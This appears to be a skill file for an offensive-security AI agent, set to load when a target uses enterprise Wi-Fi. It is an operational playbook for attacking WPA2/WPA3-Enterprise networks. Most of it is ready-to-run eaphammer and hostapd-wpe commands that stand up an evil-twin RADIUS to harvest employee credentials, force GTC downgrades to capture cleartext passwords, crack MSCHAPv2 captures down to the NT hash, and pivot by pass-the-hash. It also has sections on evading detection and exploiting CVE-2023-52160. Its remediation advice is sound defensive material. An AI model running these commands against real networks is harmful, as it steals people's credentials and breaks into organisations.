---
name: godmode-wpa-enterprise
description: "Attack WPA2/WPA3-Enterprise (802.1X/EAP) in authorized assessments: stand up an evil-twin RADIUS with hostapd-wpe or eaphammer to harvest EAP identities and MSCHAPv2 challenge/response (crack with hashcat -m 5500 / asleap, or recover the NT hash with a DES keyspace search via hashcat -m 14000), exploit missing or misconfigured server-certificate validation in PEAP and EAP-TTLS (incl. CVE-2023-52160 wpa_supplicant PEAP phase-2 bypass), force EAP-method (GTC) downgrade to capture cleartext credentials, and EAP-relay flows (wpa_sycophant). Covers the EAP-TLS vs PEAP/TTLS/GTC method matrix, client cert-validation abuse, NT-hash pass-the-hash pivot, and WPA3-Enterprise 192-bit considerations. Load when a target shows WPA2/WPA3 Enterprise (AUTH MGT, 802.1X) and you need to capture or crack EAP credentials. See arsenal.md and bypasses.md."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "WPA2/WPA3-Enterprise (802.1X/EAP) Wi-Fi"
severity: critical
difficulty: advanced
triggers:
  - "wpa enterprise"
  - "802.1x attack"
  - "eap credentials"
  - "evil twin radius"
  - "eaphammer"
  - "hostapd-wpe"
  - "peap mschapv2 crack"
  - "gtc downgrade"
  - "eap-tls"
tags:
  - wireless
  - enterprise
  - 802-1x
  - eap
  - radius
  - evil-twin
  - credential-access
mitre:
  - T1557.004
  - T1557
  - T1110.002
  - T1040
  - T1649
capec:
  - CAPEC-94
  - CAPEC-611
  - CAPEC-49
cwe:
  - CWE-295
  - CWE-300
  - CWE-287
  - CWE-327
tools:
  - eaphammer
  - hostapd-wpe
  - hostapd-mana
  - asleap
  - hashcat
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-evil-twin
  - godmode-wpa3-sae
  - godmode-wpa2-psk
authorization: required
sources:
  - title: "eaphammer — Attacking WPA EAP and WPA2 EAP Networks (wiki)"
    url: "https://github.com/s0lst1c3/eaphammer/wiki/VIII.-Attacking-WPA-EAP-and-WPA2-EAP-Networks"
    kind: tool
  - title: "eaphammer — project / README"
    url: "https://github.com/s0lst1c3/eaphammer"
    kind: tool
  - title: "hostapd-wpe (OpenSecurityResearch)"
    url: "https://github.com/OpenSecurityResearch/hostapd-wpe"
    kind: tool
  - title: "asleap — MSCHAPv2 / LEAP cracking"
    url: "https://github.com/joswr1ght/asleap"
    kind: tool
  - title: "hashcat — example hashes (5500 NetNTLMv1, 14000 DES, 27000 NetNTLMv1 (NT))"
    url: "https://github.com/hashcat/hashcat/blob/master/docs/hashcat-example-hashes.md"
    kind: docs
  - title: "Microsoft MSRC — Weaknesses in MS-CHAPv2 authentication (single DES 2^56; third key 2^16)"
    url: "https://www.microsoft.com/en-us/msrc/blog/2012/08/weaknesses-in-ms-chapv2-authentication"
    date: "2012-08-20"
    kind: advisory
  - title: "evilmog — ntlmv1-multi (MSCHAPv2/NTLMv1 to hashcat -m 14000, CT3 recovery)"
    url: "https://github.com/evilmog/ntlmv1-multi"
    kind: tool
  - title: "SpecterOps — Modern Wireless Tradecraft Pt I (EAP relay / evil twin)"
    url: "https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/"
    date: "2019-08"
    kind: research
  - title: "HackTricks — Pentesting Wifi (WPA-Enterprise)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
  - title: "NVD — CVE-2023-52160 (wpa_supplicant PEAP phase-2 authentication bypass)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-52160"
    date: "2024-02"
    kind: cve
  - title: "Top10VPN — WiFi vulnerabilities (CVE-2023-52160 / CVE-2023-52161)"
    url: "https://www.top10vpn.com/research/wifi-vulnerabilities/"
    date: "2024-02"
    kind: research
  - title: "SensePost — PEAP relay attacks with wpa_sycophant"
    url: "https://sensepost.com/blog/2019/peap-relay-attacks-with-wpa_sycophant/"
    date: "2019"
    kind: research
  - title: "RFC 2759 — Microsoft PPP CHAP Extensions, Version 2"
    url: "https://www.rfc-editor.org/rfc/rfc2759"
    date: "2000-01"
    kind: standard
  - title: "Google Cloud / Mandiant — Releasing Net-NTLMv1 rainbow tables"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/net-ntlmv1-deprecation-rainbow-tables/"
    date: "2026-01-15"
    kind: research
  - title: "OKIOK — An NTLMv1 hash, a hundred dollars and a dream (notes crack.sh has been down for years)"
    url: "https://www.okiok.com/news/an-ntlmv1-hash-a-hundred-dollars-and-a-dream/"
    date: "2024-04-22"
    kind: research
---

# WPA2/WPA3-Enterprise (802.1X/EAP) — Evil-Twin RADIUS & EAP Credential Capture

Enterprise Wi-Fi authenticates each user against a RADIUS server over an EAP method, so there is no shared PSK to crack. The attack surface is the **client's willingness to talk to a rogue authentication server**: if a client doesn't rigorously validate the RADIUS server's certificate, an evil-twin AP + rogue RADIUS can complete (or downgrade) the EAP exchange and **harvest the user's credentials** (identity + MSCHAPv2 challenge/response, or cleartext via GTC). A single captured domain credential often unlocks far more than the Wi-Fi.

> **Authorization & RF:** This impersonates the corporate SSID and captures **real employee credentials** — extremely sensitive. Requires explicit written authorization, strict handling/destruction of captured creds, and a tight test window. The rogue AP transmits and may deauth clients to migrate them (affects bystanders). See `godmode-rules-of-engagement` and `godmode-wifi`.

## Quick Workflow

1. **Recon** (`godmode-wifi-recon`): confirm `AUTH MGT` / 802.1X, note SSID, channel, and the **EAP method(s)** clients use (PEAP, EAP-TTLS, EAP-TLS, EAP-GTC).
2. **If EAP-TLS (mutual certs):** no password to steal — pivot to cert/device theft or other vectors; evil-twin yields little.
3. **If PEAP / EAP-TTLS (password-based):** stand up an **evil-twin RADIUS** (eaphammer/hostapd-wpe) cloning the SSID; rely on weak/absent **server-cert validation** on clients.
4. **Capture** EAP identity + MSCHAPv2 challenge/response; or **force GTC downgrade** for cleartext.
5. **Crack** MSCHAPv2 offline (`hashcat -m 5500` / `asleap`) — or, when the password resists wordlists, run a full DES keyspace search (`hashcat -m 14000`) that recovers the NT hash whatever the password strength.
6. **Prove impact** (valid domain creds) and **report** with remediation (cert pinning, EAP-TLS).

---

## Recon — identify the EAP method (decisive)

The EAP method determines whether evil-twin works:

| EAP method | Password-based? | Evil-twin outcome |
|---|---|---|
| **EAP-TLS** | No (mutual X.509) | Client authenticates the *server* cert AND presents its own — rogue RADIUS can't impersonate; little to steal. Pivot elsewhere. |
| **PEAP (MSCHAPv2)** | Yes | If client doesn't validate server cert → capture MSCHAPv2 challenge/response → crack. **Most common & most attackable.** |
| **EAP-TTLS (PAP/MSCHAPv2)** | Yes | Same; PAP inner = **cleartext** creds if captured. |
| **EAP-GTC** | Yes (cleartext token) | Cleartext creds; the target of GTC-downgrade. |

```bash
# from godmode-wifi-recon: AUTH MGT indicates Enterprise. Inspect EAP in a capture:
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity
# watch the AP->client EAP negotiation to see which methods are offered/accepted
```

---

## Attack — Evil-Twin RADIUS with eaphammer (primary)

**eaphammer** (s0lst1c3) wraps a modified **hostapd-wpe** to run targeted evil-twin attacks against WPA-Enterprise. It clones the SSID, presents a (self-signed or look-alike) server cert, and logs EAP identities + MSCHAPv2 hashes from clients that connect.

```bash
# 1. generate a server certificate (look-alike CN/org improves success on lax clients)
./eaphammer --cert-wizard

# 2. stand up the evil twin on the target SSID/channel and capture creds
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds
#   --creds       : harvest EAP identities + MSCHAPv2 challenge/response
#   output: identity + the hashcat-ready MSCHAPv2 line for each victim that associates
```

**hostapd-wpe** directly (the engine eaphammer builds on):

```bash
# edit hostapd-wpe.conf: interface, ssid, channel, eap_user file; then:
sudo hostapd-wpe hostapd-wpe.conf
# logs: username, challenge, response, and an asleap/john/hashcat-ready line
```

Clients only connect to the rogue RADIUS if they **don't validate the server certificate** (or validate it loosely). Misconfigured BYOD/manual profiles are the usual win; well-managed devices with pinned CA + server name will refuse.

---

## Attack — EAP Method (GTC) Downgrade

EAP method negotiation is driven by the AP, so a rogue AP can try to steer clients to the **weakest** method they'll accept. eaphammer's default behaviour attempts a **GTC downgrade first** (to capture cleartext), then falls back to stronger methods; a full weakest-first negotiation is available too.

```bash
# attempt GTC downgrade explicitly (cleartext creds if the client accepts)
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate gtc-downgrade
# negotiate from weakest -> strongest (try everything)
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate weakest
```

If a client accepts GTC, you get the password in cleartext (no cracking). Many mobile clients are especially exposed to this because they'll renegotiate methods readily. The structural fix requires changes to hostapd that upstream has not planned, so this remains viable against permissive clients.

---

## Cracking Captured MSCHAPv2

PEAP/EAP-TTLS with MSCHAPv2 yields a challenge/response you crack offline. MSCHAPv2's NT-hash-in-three-DES design is weak:

```bash
# hashcat: NetNTLMv1 / MSCHAPv2 == mode 5500
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best66.rule

# asleap: dictionary attack against MSCHAPv2/LEAP challenge-response
asleap -C <challenge> -R <response> -W wordlist.txt

# structural weakness (Marlinspike/Hulton, DEF CON 20, 2012; MSRC 2012-08-20):
#   the 16-byte NT hash is zero-padded to 21 bytes and split into three 7-byte DES keys.
#   K1 and K2 are full 56-bit keys; K3 holds only the last 2 NT-hash bytes + 5 zero bytes,
#   so K3 falls to a 2^16 search. All three keys encrypt the same 8-byte challenge hash,
#   so one sweep of the 2^56 DES keyspace finds K1 and K2 together.
# crack.sh, the old hosted service for this, has been down "for maintenance" since at least 2022 (OKIOK, 2024-04);
#   run the DES search yourself (a full 2^56 search; OKIOK used rented multi-GPU cloud instances):
ntlmv1-multi --mschapv2 '<capture in John MSCHAPv2 format>' --hashcat   # emits CT1/CT2 lines for -m 14000 and the CT3 part
hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset des.txt ?1?1?1?1?1?1?1?1
#   convert each cracked DES key with hashcat-utils deskey_to_ntlm.pl, add the CT3 bytes -> full NT hash
# check a recovered or candidate NT hash against the capture (NT-hash "shucking"):
hashcat -m 27000 mschap.hash nt-candidates.txt                                       # NetNTLMv1 / NetNTLMv1+ESS (NT)
```

Mandiant's January 2026 Net-NTLMv1 rainbow tables do **not** apply here: they need the fixed challenge `1122334455667788` that Responder can force in SMB/HTTP NTLMv1, while the MSCHAPv2 challenge hash is SHA-1 over the client's random peer challenge, the authenticator challenge and the username (RFC 2759), so it differs per exchange.

Recovering the password (or even just the **NT hash**) is often enough: the NT hash can be reused for domain auth (pass-the-hash) and the cleartext for anything password-based. Treat captured enterprise creds as a critical finding.

---

## EAP-TLS and WPA3-Enterprise notes

- **EAP-TLS** uses mutual certificates — there's no password to phish, and the client checks the server cert, so evil-twin RADIUS fails. Attack the **client private key/cert** (endpoint theft, exportable keys, weak enrollment) instead, or pivot to other access.
- **WPA3-Enterprise (192-bit / CNSA)** mandates stronger crypto and **server-cert validation**, and PMF is required — raising the bar. Standard WPA2-Enterprise in transition is still the soft target.

---

## Attack — CVE-2023-52160 (wpa_supplicant PEAP phase-2 bypass)

Disclosed Feb 2024 by Mathy Vanhoef and Héloïse Gollier with Top10VPN, **CVE-2023-52160** affects `wpa_supplicant` **through 2.10**. When a client is configured for PEAP **without verifying the RADIUS server's TLS certificate** (the common BYOD/manual-profile misconfig), an evil-twin AP can skip phase-2 entirely by sending an **EAP-TLV Success** packet — the supplicant treats the session as authenticated and **associates to the rogue AP with no credentials exchanged**. The attacker doesn't even need to harvest/crack MSCHAPv2; they get the victim onto their network (traffic interception, captive-portal cred phishing, onward attack) for free.

```bash
# Pre-req: target is Android/Linux wpa_supplicant <=2.10 with PEAP and no CA/server-name pinned.
# Evil-twin PEAP; the bypass is a protocol behavior, not a special tool flag — a modified
#   hostapd/radius that returns EAP-TLV Success before phase-2 triggers it. Confirm client
#   association without a phase-2 exchange in the capture:
tshark -r cap.pcapng -Y "eap.code==3" -T fields -e eap.type   # EAP-Success/TLV before MSCHAPv2 = bypass
```

This is the strongest reason to pin **both** the CA and the RADIUS server name on every client — unverified-cert PEAP is now a direct association bypass, not merely a cred-capture risk. (The sibling **CVE-2023-52161** hit Intel's iNet Wireless Daemon (iwd) AP mode; fixed in iwd 2.14.)

---

## Command Arsenal

Curated evil-twin RADIUS + crack set. The **exhaustive** version — full `eaphammer` flag matrix (hostile-portal, captive-portal, known-beacons, `--negotiate`), `hostapd-wpe` config and `eap_user` file, `wpa_sycophant` relay setup, `crEAP`/`air-hammer` online password spray, and the MSCHAPv2→NT-hash→pass-the-hash chain — is in [`arsenal.md`](arsenal.md). You are capturing **real employee credentials** — strict handling, tight window, in-scope SSIDs only.

```bash
# --- 0. identify EAP method (decisive) ---
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity   # type 13=TLS,25=PEAP,21=TTLS,6=GTC

# --- 1. evil-twin RADIUS cred harvest (PEAP/TTLS targets) ---
./eaphammer --cert-wizard                                             # look-alike CN/org raises success on lax clients
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds
#   --creds -> EAP identity + hashcat-ready MSCHAPv2 line per victim

# --- 2. force cleartext via GTC downgrade / weakest-first negotiation ---
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate gtc-downgrade
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate weakest

# --- 3. hostapd-wpe engine directly ---
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf                    # logs user/challenge/response + asleap line

# --- 4. crack captured MSCHAPv2 (NT-hash reduces to one DES block) ---
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best66.rule         # NetNTLMv1/MSCHAPv2
asleap -C <challenge> -R <response> -W rockyou.txt
#   strong password? full DES search: ntlmv1-multi --mschapv2 ... then hashcat -m 14000 -> NT hash -> pass-the-hash into AD
```

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2024-02 | **CVE-2023-52160 — wpa_supplicant PEAP phase-2 bypass** | `wpa_supplicant` ≤2.10, PEAP, **no cert validation** | evil-twin returns EAP-TLV Success before phase-2 → victim **associates with no creds exchanged**. Android/Linux. CVSS 6.5. ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-52160)) |
| 2024-02 | **CVE-2023-52161 — iNet Wireless Daemon (iwd) AP** | Linux iwd acting as AP | sibling disclosure; lets an attacker join a protected network by sending Msg4/4 with an all-zero key. Fixed in iwd 2.14. |
| 2024-05 | **SSID Confusion (CVE-2023-52424)** also lists 802.1X/EAP/Mesh | enterprise clients | SSID not bound to key derivation — lure/downgrade aid |
| ongoing | **EAP relay** (wpa_sycophant + hostapd-mana) | PEAP/TTLS where creds can't be cracked | relay the victim's inner auth live to the real AP to authenticate the attacker — no cracking needed. SensePost. |
| ongoing | **GTC downgrade** to cleartext creds | PEAP/TTLS clients that accept GTC | eaphammer `--negotiate gtc-downgrade`; upstream hostapd structural fix not planned |
| ongoing | **Evil-twin RADIUS cred harvest** (eaphammer/hostapd-wpe) | clients not validating server cert | the dominant enterprise attack; relies on client misconfig |
| ongoing | **MSCHAPv2 → NT hash** recovery (DES weakness) | any PEAP/TTLS-MSCHAPv2 capture | hashcat -m 5500 / asleap (wordlist); hashcat -m 14000 full 2^56 DES search for K1+K2, 2^16 for K3 (crack.sh service offline); NT-hash reuse = pass-the-hash into AD |
| ongoing | **WPA3-Enterprise + mandatory cert validation** closes evil-twin | WPA3-Ent / 6 GHz | expect evil-twin to fail where properly deployed |

Verify any CVE/version claim against vendor/NVD advisories before reporting.

## Proving Impact (Safe PoC)

- The PoC is **valid, authorized-scope credentials** (or the NT hash) captured from a consenting test client, demonstrated against an in-scope auth check — **do not** use real employee creds beyond proving capture, and destroy captured data per the ROE.
- Screenshot the eaphammer/hostapd-wpe cred log (redact real usernames in the report as agreed) with timestamps.
- Prefer testing with a **designated test account/device** where the client's (mis)validation can be shown without exposing bystanders' passwords.

## Bypass Playbook & OPSEC

Each enterprise control mapped to the technique that beats it (or that it defeats). Cross-cutting Wi-Fi controls are in the umbrella `godmode-wifi/bypasses.md`; enterprise-specific depth (EAP method matrix, cert-validation failure modes, relay topology, outer/inner identity handling) is in [`bypasses.md`](bypasses.md). You are handling **real credentials** — authorized/in-scope only.

| Defense | What it blocks | Bypass / reality |
|---|---|---|
| **No server-cert validation on client** (misconfig) | nothing — this is the win | evil-twin RADIUS harvests MSCHAPv2; with PEAP+`wpa_supplicant`≤2.10 even **CVE-2023-52160** lets you associate the victim with no creds at all |
| **CA pinned but not server name** | partial | any cert from the same (often public) CA is accepted — a look-alike cert from that CA still works; must pin CA **and** server subject/name |
| **CA + server name pinned, user can't override** | evil-twin entirely | correct config — report "secure." Pivot to EAP-TLS cert/endpoint theft or other vectors |
| **EAP-TLS (mutual certs)** | password phishing | no password to steal; attack the **client private key/cert** (exportable keys, weak enrollment, endpoint theft) |
| **Creds can't be cracked (strong pwd)** | offline MSCHAPv2 crack | **EAP relay** (wpa_sycophant): relay the victim's inner auth to the real AP live — authenticate *as the attacker* without recovering the password |
| **GTC/PAP disabled** | downgrade-to-cleartext | fall back to MSCHAPv2 capture + crack, or relay |
| **PMF required + WPA3-Enterprise** | deauth migration, downgrade | reduces client-herding; evil-twin itself still works pre-association if cert validation is weak |
| **RADIUS logs / unknown-NAS alerting** | stealth | minimize twin airtime, match OUI/RSN, prefer one targeted client; the bypass working silently *is* the finding — log your own timestamps |

## Detection / Defender View

- **Rogue/evil-twin AP** advertising the corporate SSID on an unexpected BSSID/OUI/channel — core WIDS/WIPS (Cisco CleanAir/DNA, Aruba/Mist AI, Ekahau, Arista/Mojo) detection.
- **RADIUS logs:** EAP attempts to an **unknown NAS/AP**, spikes in MSCHAPv2 failures, identities seen authenticating off-network, or sudden GTC/weak-method requests (clients normally negotiate PEAP) → downgrade indicator.
- **EAP Nak storms:** eaphammer's method negotiation produces EAP-Nak frames a WIDS can flag.
- **Deauth** used to migrate clients to the twin shows the usual deauth signature (louder where PMF absent).
- **Client-side:** a cert-validation prompt / "can't verify server" on managed devices is the user-visible tell — train users to report it and (better) remove the choice via managed profiles.

## Remediation

- **Prefer EAP-TLS** (mutual certificates) — removes the password and the phishable server-trust decision.
- **If using PEAP/EAP-TTLS, enforce strict server-certificate validation on every client via managed profiles**: pin the **CA** *and* the **RADIUS server name/subject**, and **disable the user's ability to accept unknown certs**. This single control defeats evil-twin RADIUS — and is now also what stops the **CVE-2023-52160** PEAP association bypass (unverified-cert PEAP is a direct bypass, not just a cred-capture risk).
- **Patch `wpa_supplicant` to >2.10** (and `iwd` ≥2.14 for CVE-2023-52161) on managed Linux/Android endpoints so the phase-2 bypass is closed even if a profile is misconfigured.
- **Disable weak inner methods** (no EAP-GTC, no PAP) to stop downgrade-to-cleartext; use MSCHAPv2 only behind validated TLS, or move to EAP-TLS.
- **Use a dedicated, private CA** for RADIUS (not a public CA the attacker can mimic).
- **WPA3-Enterprise + PMF required**; enforce PMF on WPA2-Enterprise where supported.
- **Deploy WIPS** with rogue-AP containment and alert on unknown-NAS EAP attempts; segment Wi-Fi from sensitive assets.

## Engagement Cheatsheet

```bash
# 1. confirm Enterprise + EAP method -> godmode-wifi-recon
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity
# 2. evil-twin RADIUS (PEAP/TTLS targets)
./eaphammer --cert-wizard
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds
# 3. force cleartext via GTC downgrade
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate gtc-downgrade
# 4. crack captured MSCHAPv2
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best66.rule
asleap -C <challenge> -R <response> -W wordlist.txt
# 5. EAP-TLS target -> no password; pivot (cert/endpoint). Report cert-validation posture.
```

## Pitfalls & OPSEC

- **EAP-TLS kills this attack** — identify the method first; don't waste time standing up a twin against mutual-cert networks.
- **Well-managed clients refuse** the rogue cert (pinned CA + server name). A "secure" result here is a strong finding — report the correct config as evidence it works.
- **You are capturing real credentials** — handle, store, and destroy them per ROE; redact in reports; never reuse beyond proof-of-impact.
- **Deauth-to-migrate is noisy and affects bystanders** — minimize, respect PMF, and only if permitted.
- **Look-alike certs** (matching CN/org) raise success on lax clients but increase detectability and legal sensitivity — stay in scope.
- Captured MSCHAPv2 → NT hash enables **pass-the-hash** into AD; coordinate with `godmode-ad-recon` and `godmode-lateral-movement` workflows and keep it in authorized scope.

## Key References

- ATT&CK: T1557.004 (Evil Twin), T1557 (AiTM), T1110.002 (Password Cracking), T1040 (Network Sniffing), T1649 (Steal/Forge Auth Certs); CWE-295 (Improper Cert Validation), CWE-300, CWE-287, CWE-327; CAPEC-94/611/49.
- eaphammer — Attacking WPA EAP networks — https://github.com/s0lst1c3/eaphammer/wiki/VIII.-Attacking-WPA-EAP-and-WPA2-EAP-Networks
- eaphammer project — https://github.com/s0lst1c3/eaphammer
- hostapd-wpe — https://github.com/OpenSecurityResearch/hostapd-wpe
- asleap — https://github.com/joswr1ght/asleap
- hashcat example hashes (5500, 14000, 27000) — https://github.com/hashcat/hashcat/blob/master/docs/hashcat-example-hashes.md
- Microsoft MSRC — Weaknesses in MS-CHAPv2 authentication (2012-08-20) — https://www.microsoft.com/en-us/msrc/blog/2012/08/weaknesses-in-ms-chapv2-authentication
- ntlmv1-multi (MSCHAPv2 to -m 14000) — https://github.com/evilmog/ntlmv1-multi
- RFC 2759 — MS-CHAPv2 (ChallengeHash, ChallengeResponse) — https://www.rfc-editor.org/rfc/rfc2759
- Google/Mandiant — Net-NTLMv1 rainbow tables (2026-01-15) — https://cloud.google.com/blog/topics/threat-intelligence/net-ntlmv1-deprecation-rainbow-tables/
- SpecterOps — Modern Wireless Attacks Pt I — https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/
- CVE-2023-52160 (PEAP phase-2 bypass) — https://nvd.nist.gov/vuln/detail/CVE-2023-52160 · Top10VPN research — https://www.top10vpn.com/research/wifi-vulnerabilities/
- SensePost — PEAP relay with wpa_sycophant — https://sensepost.com/blog/2019/peap-relay-attacks-with-wpa_sycophant/
- OKIOK (2024-04-22), notes crack.sh has been down for years — https://www.okiok.com/news/an-ntlmv1-hash-a-hundred-dollars-and-a-dream/
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
- Full command arsenal: [`arsenal.md`](arsenal.md) · Enterprise-specific bypass/OPSEC: [`bypasses.md`](bypasses.md)
